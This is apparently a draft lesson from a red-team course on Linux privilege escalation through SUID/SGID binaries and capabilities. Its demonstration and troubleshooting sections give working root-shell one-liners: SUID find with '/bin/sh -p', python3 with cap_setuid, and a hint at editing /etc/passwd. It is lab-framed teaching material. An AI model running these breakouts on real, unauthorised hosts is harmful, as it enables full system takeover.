---
title: SUID, SGID, and Capabilities
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [05-linux-privesc/01-methodology-and-linpeas]
tools: [find, getcap, gtfobins]
lab-safe: yes
---

# Lesson 05.02 — SUID, SGID, and Capabilities

> After this lesson you can find SUID/SGID binaries and files with dangerous capabilities, and use GTFOBins to turn them into a root shell or file read/write.

## 1. Concept

Normally a program runs with *your* privileges. A **SUID** bit makes it run as the file's **owner** (often root) regardless of who launches it; **SGID** does the same for the group. **Capabilities** are fine-grained slices of root power (e.g. `cap_setuid`) granted to a binary. When the "wrong" program has these, you inherit its power.

Analogy: a SUID-root binary is a staff keycard left in a public machine — anyone who uses the machine briefly acts as staff.

New terms (→ `GLOSSARY.md`): **SUID/SGID bit**, **effective UID**, **capability**, **GTFOBins**.

## 2. Why it matters

- **Defender's view:** audit SUID/capabilities; most custom SUID binaries and `cap_setuid`/`cap_dac_read_search` grants are misconfigurations to remove.
- **Attacker's view:** a single non-standard SUID binary (or `python3` with `cap_setuid`) is often the whole privesc.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `find / -perm -4000 -type f 2>/dev/null` | List SUID binaries |
| `find / -perm -2000 -type f 2>/dev/null` | List SGID binaries |
| `getcap -r / 2>/dev/null` | List file capabilities |
| `ls -la /usr/bin/<name>` | Confirm `rws` (SUID) bit |
| `<binary>` + GTFOBins SUID section | The actual breakout |

## 4. Demonstration

**Find SUID, spot the odd one out:**

```bash
find / -perm -4000 -type f 2>/dev/null
```

```text
/usr/bin/passwd
/usr/bin/sudo
/usr/bin/find        ← not normally SUID
/usr/bin/env         ← not normally SUID
```

`/usr/bin/find` is SUID-root here. GTFOBins' SUID entry:

```bash
find . -exec /bin/sh -p \; -quit
```

```text
# id
uid=33(www-data) euid=0(root)
# -p keeps the elevated euid
```

**Capabilities example** — `python3` with `cap_setuid`:

```bash
getcap -r / 2>/dev/null
```

```text
/usr/bin/python3.11 = cap_setuid+ep
```

```bash
/usr/bin/python3.11 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

```text
# id → uid=0(root)
```

What to notice: compare the SUID list against a normal system; the *unexpected* entry is your target. For any SUID/SGID/cap binary, the GTFOBins page gives the exact one-liner. `/bin/sh -p` preserves the elevated privileges (a plain shell may drop them).

## 5. Hands-on practice

Target: *a lab box with a low-priv shell.*

1. Enumerate SUID, SGID, and capabilities with the three commands.
2. Compare the SUID list to a clean reference; flag anything unusual.
3. Pick one (e.g. `find`, `vim`, `nmap`, `cp`, `python`) and find its GTFOBins SUID entry.
4. Execute the breakout; confirm `euid=0` or a root shell.
5. If it's a capability binary, root via the capability instead.

## 6. Verification

- [ ] I listed SUID, SGID, and capability files.
- [ ] I identified a non-standard entry.
- [ ] I used GTFOBins to exploit it.
- [ ] I obtained root (`id` shows uid or euid 0).

## 7. Check yourself

1. What does the SUID bit change about how a program runs?
2. How do capabilities differ from SUID?
3. Why `/bin/sh -p` instead of `/bin/sh`?
4. How do you decide which SUID binary to attack?

(Answers at the bottom.)

## 8. Ethics and safety note

These breakouts give full root. Only on lab/authorized hosts. Don't modify system binaries' SUID bits on shared machines. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the SUID/caps listing, the chosen binary, and the GTFOBins breakout to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add linux-privesc 05.02 (suid sgid capabilities)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Breakout drops privs | Missing `-p` | Use `/bin/sh -p`, or a method that keeps euid |
| Binary not on GTFOBins | Custom binary | `strings`/`ltrace` it; it may call another binary via relative PATH (see 05.03) |
| `getcap` empty | None set, or no getcap | Normal; move to cron/sudo/kernel |
| SUID shell exits instantly | Shell drops SUID | Try `-p`, or use the binary's file-write to edit `/etc/passwd` |

## Further reading

- GTFOBins; Linux capabilities man page (`capabilities(7)`); HackTricks SUID/capabilities.

## Answers

1. It runs with the file owner's privileges (e.g. root), not the user who launched it.
2. Capabilities grant specific root powers (setuid, raw sockets, file read) rather than full owner identity — finer-grained.
3. `-p` tells the shell to preserve the elevated effective UID; without it the shell may reset to your real UID.
4. The one that's non-standard/custom or has a known GTFOBins breakout — compare against a normal SUID baseline.
